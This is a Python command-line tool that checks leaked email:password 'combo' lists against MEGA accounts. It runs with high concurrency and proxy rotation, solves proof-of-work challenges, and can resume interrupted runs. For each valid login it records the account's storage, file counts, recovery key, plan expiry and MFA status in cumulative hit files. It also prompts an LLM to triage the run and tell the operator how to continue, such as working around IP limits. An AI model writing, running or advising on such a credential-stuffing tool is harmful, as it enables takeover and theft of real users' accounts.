"""CLI: validate a combo file against MEGA and write a structured report.

Designed for unattended runs on a headless box: live progress on one line,
resumable output, and a machine-readable report alongside the human one.

Examples
--------
    python -m tools.check_combos combos.txt
    python -m tools.check_combos combos.txt --concurrency 32 --proxies proxies.txt
    python -m tools.check_combos combos.txt --limit 500 --no-enrich
    python -m tools.check_combos combos.txt --dry-run
    python -m tools.check_combos combos.txt --max-errors 100 --summary
"""

from __future__ import annotations

import argparse
import asyncio
import json
import logging
import signal
import sys
import time
from collections import Counter
from datetime import datetime
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))

from core.combos import load_combo_stats, load_combos  # noqa: E402
from core.mega_authenticator import MegaAuthenticator  # noqa: E402

logger = logging.getLogger("check_combos")


def _load_proxies(path: str | None) -> list[str]:
    if not path:
        return []
    proxies = []
    for line in Path(path).read_text(encoding="utf-8").splitlines():
        line = line.strip()
        if not line or line.startswith("#"):
            continue
        proxies.append(line if "://" in line else f"http://{line}")
    return proxies


def _read_state(state_path: Path) -> list[dict]:
    rows: list[dict] = []
    if not state_path.exists():
        return rows
    with open(state_path, "r", encoding="utf-8", errors="replace") as handle:
        for line in handle:
            try:
                rows.append(json.loads(line))
            except Exception:
                continue
    return rows


def _append_hits(hits: list[dict], combined: Path) -> None:
    """Append new hits to the cross-run file, skipping ones already there."""
    seen: set[str] = set()
    if combined.exists():
        with open(combined, "r", encoding="utf-8", errors="replace") as handle:
            for line in handle:
                seen.add(line.split(" | ", 1)[0].strip())
    with open(combined, "a", encoding="utf-8") as handle:
        for hit in hits:
            key = f"{hit.get('email')}:{hit.get('password')}"
            if key in seen:
                continue
            seen.add(key)
            handle.write(_format_hit(hit) + "\n")


def _format_hit(hit: dict) -> str:
    return (
        f"{hit['email']}:{hit['password']} | {hit.get('account_type')} | "
        f"{hit.get('total_gb')}GB total / {hit.get('used_gb')}GB used | "
        f"{hit.get('file_count')} files / {hit.get('folder_count')} folders | "
        f"recovery={hit.get('recovery_key')} | expires={hit.get('pro_expires') or 'n/a'} | "
        f"mfa={hit.get('mfa_enabled')}"
    )


def _write_reports(state_path: Path, outdir: Path, stats: dict) -> dict:
    """Build the hit list and JSON report from the streamed state file."""
    outdir.mkdir(parents=True, exist_ok=True)
    stamp = datetime.now().strftime("%Y%m%d_%H%M%S")

    rows = _read_state(state_path)
    hits = [r for r in rows if r.get("status") == "hit"]
    fails = [r for r in rows if r.get("status") == "fail"]
    errors = [r for r in rows if r.get("status") == "error"]

    hits_file = outdir / f"hits_{stamp}.txt"
    with open(hits_file, "w", encoding="utf-8") as handle:
        for hit in hits:
            handle.write(_format_hit(hit) + "\n")

    combined = outdir / "hits_all.txt"
    _append_hits(hits, combined)

    report = outdir / f"report_{stamp}.json"
    report.write_text(
        json.dumps(
            {
                "generated_at": stamp,
                "stats": stats,
                "counts": {"hits": len(hits), "fails": len(fails), "errors": len(errors)},
                "error_breakdown": dict(
                    Counter((e.get("error") or "unknown")[:120] for e in errors).most_common(20)
                ),
                "hits": hits,
                "errors": errors,
            },
            indent=2,
            default=str,
        ),
        encoding="utf-8",
    )
    return {"hits": str(hits_file), "report": str(report), "combined": str(combined)}


async def _summarise(stats: dict, outdir: Path | None) -> str | None:
    """Ask the configured model for a short triage note. Fail-soft."""
    from core.ai.llm import LLMError, from_env

    client = from_env()
    if client is None:
        print("summary: no LLM configured (set LLM_BASE_URL/LLM_API_KEY or OLLAMA_HOST)")
        return None
    # Reasoning models can take minutes; a summary is best-effort, so give it
    # a generous deadline instead of the transport default.
    if hasattr(client, "timeout"):
        client.timeout = max(getattr(client, "timeout", 0), 240.0)
    prompt = (
        "You are triaging a finished MEGA credential-validation run. Reply with at "
        "most 120 words, no markdown heading.\n\n"
        f"checked={stats.get('checked')} hits={stats.get('hits')} fails={stats.get('fails')} "
        f"errors={stats.get('errors')} pow_solves={stats.get('pow_solves')} "
        f"cpm={stats.get('cpm')} latency_p95={stats.get('latency_p95')}s "
        f"stop_reason={stats.get('stop_reason')!r}\n\n"
        "Say whether the run is usable (are the errors a network/IP-budget problem "
        "or a credential problem?), which metric proves it, and what the operator "
        "should do next. Be specific and brief."
    )
    try:
        text = await client.generate(prompt, temperature=0.1, max_tokens=300)
    except (LLMError, Exception) as exc:  # noqa: BLE001 - a summary is never fatal
        print(f"summary: failed ({exc})")
        return None
    finally:
        await client.close()

    text = text.strip()
    if not text:
        return None
    print(f"\nsummary:\n{text}\n")
    if outdir:
        outdir.mkdir(parents=True, exist_ok=True)
        stamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        (outdir / f"summary_{stamp}.txt").write_text(text + "\n", encoding="utf-8")
    return text


async def run(args: argparse.Namespace) -> int:
    path = Path(args.combo_file)
    if not path.exists():
        print(f"combo file not found: {path}", file=sys.stderr)
        return 2

    counts = load_combo_stats(path)
    combos = load_combos(path)
    if not combos:
        print(
            f"no parseable email:password rows in {path} "
            f"({counts['lines']:,} lines read).\n"
            "This checker validates MEGA accounts, which are email based. "
            "Phone-number:password lists cannot be tested here.",
            file=sys.stderr,
        )
        return 2
    if args.limit:
        combos = combos[: args.limit]

    skipped = counts["lines"] - counts["valid"]
    print(
        f"file: {path.name} | lines={counts['lines']:,} valid={counts['valid']:,} "
        f"unique={counts['unique']:,} | skipped_rows={skipped:,}"
    )

    if args.dry_run:
        print(f"dry run: {len(combos):,} testable rows, nothing sent to MEGA")
        for email, password in combos[:10]:
            print(f"  {email}  (password {len(password)} chars)")
        return 0

    outdir = Path(args.outdir)
    outdir.mkdir(parents=True, exist_ok=True)
    state_path = Path(args.state) if args.state else outdir / f"state_{path.stem}.jsonl"

    done: set[tuple[str, str]] = set()
    if args.resume and state_path.exists():
        for row in _read_state(state_path):
            try:
                done.add((row["email"].lower(), row["password"]))
            except Exception:
                continue
        print(f"resume: {len(done):,} already checked, skipping them")

    pending = [c for c in combos if c not in done] if done else combos
    print(f"testing={len(pending):,}")
    if not pending:
        print("nothing left to check")
        return 0

    authenticator = MegaAuthenticator(
        concurrency=args.concurrency,
        proxies=_load_proxies(args.proxies),
        enrich=not args.no_enrich,
    )

    loop = asyncio.get_running_loop()
    for sig in (signal.SIGINT, signal.SIGTERM):
        try:
            loop.add_signal_handler(sig, authenticator.stop)
        except NotImplementedError:  # pragma: no cover - Windows
            pass

    state_handle = open(state_path, "a", encoding="utf-8")

    def stream(result) -> None:
        state_handle.write(json.dumps(result.as_dict(), default=str) + "\n")
        state_handle.flush()

    started = time.time()

    def progress(checked: int, total: int, stats: dict) -> None:
        elapsed = max(time.time() - started, 1e-6)
        cpm = checked / elapsed * 60
        eta = (total - checked) / max(cpm, 1e-6) * 60
        sys.stdout.write(
            f"\r[{checked:,}/{total:,}] cpm={cpm:,.0f} hits={stats['hits']} "
            f"fails={stats['fails']} errors={stats['errors']} "
            f"pow={stats['pow_solves']} eta={eta:,.0f}s   "
        )
        sys.stdout.flush()

    accounts = [{"email": email, "password": password} for email, password in pending]
    try:
        await authenticator.check_accounts(
            accounts,
            progress,
            on_result=stream,
            retain_all=False,
            max_errors=args.max_errors,
            stop_after_hits=args.stop_after_hits,
        )
    finally:
        state_handle.close()
        authenticator.close()
    print()

    elapsed = time.time() - started
    stats = authenticator.get_stats()
    stats["elapsed_seconds"] = round(elapsed, 2)
    stats["cpm"] = round(stats["checked"] / max(elapsed, 1e-6) * 60, 1)
    stats["requests"] = authenticator.stats["requests"]

    print(
        f"done in {elapsed:,.0f}s | cpm={stats['cpm']:,.0f} | hits={stats['hits']} "
        f"fails={stats['fails']} errors={stats['errors']} | pow_solves={stats['pow_solves']}"
        + (f" | stopped: {stats['stop_reason']}" if stats.get("stop_reason") else "")
    )

    files = _write_reports(state_path, outdir, stats)
    print(f"hits -> {files['hits']}")
    print(f"all hits -> {files['combined']}")
    print(f"report -> {files['report']}")
    print(f"state -> {state_path} (re-run with --resume to continue)")

    if args.summary:
        await _summarise(stats, outdir)
    return 0


def build_parser() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(description="Validate email:password combos against MEGA")
    parser.add_argument("combo_file", help="path to a combo file (email:password per line)")
    parser.add_argument("--concurrency", type=int, default=32, help="in-flight requests (default: 32)")
    parser.add_argument("--proxies", help="path to a proxy list, one per line")
    parser.add_argument("--limit", type=int, help="only test the first N combos")
    parser.add_argument("--no-enrich", action="store_true", help="skip storage/plan/file lookups on hits")
    parser.add_argument("--outdir", default="results", help="output directory (default: results)")
    parser.add_argument(
        "--state",
        help="streaming state file (default: <outdir>/state_<combo file stem>.jsonl)",
    )
    parser.add_argument(
        "--resume",
        action="store_true",
        help="skip combos already recorded in the state file",
    )
    parser.add_argument(
        "--max-errors",
        type=int,
        help="stop the run after this many errors (transport collapse guard)",
    )
    parser.add_argument(
        "--stop-after-hits",
        type=int,
        help="stop the run once this many hits are found",
    )
    parser.add_argument(
        "--dry-run",
        action="store_true",
        help="parse and report what would be tested, without contacting MEGA",
    )
    parser.add_argument(
        "--summary",
        action="store_true",
        help="ask the configured LLM for a short triage note when the run ends",
    )
    parser.add_argument("-v", "--verbose", action="store_true")
    return parser


def main(argv: list[str] | None = None) -> int:
    args = build_parser().parse_args(argv)
    logging.basicConfig(
        level=logging.DEBUG if args.verbose else logging.WARNING,
        format="%(asctime)s %(levelname)s %(name)s: %(message)s",
    )
    if not 1 <= args.concurrency <= 256:
        print("--concurrency must be between 1 and 256", file=sys.stderr)
        return 2
    try:
        return asyncio.run(run(args))
    except KeyboardInterrupt:
        print("\ninterrupted", file=sys.stderr)
        return 130


if __name__ == "__main__":
    raise SystemExit(main())
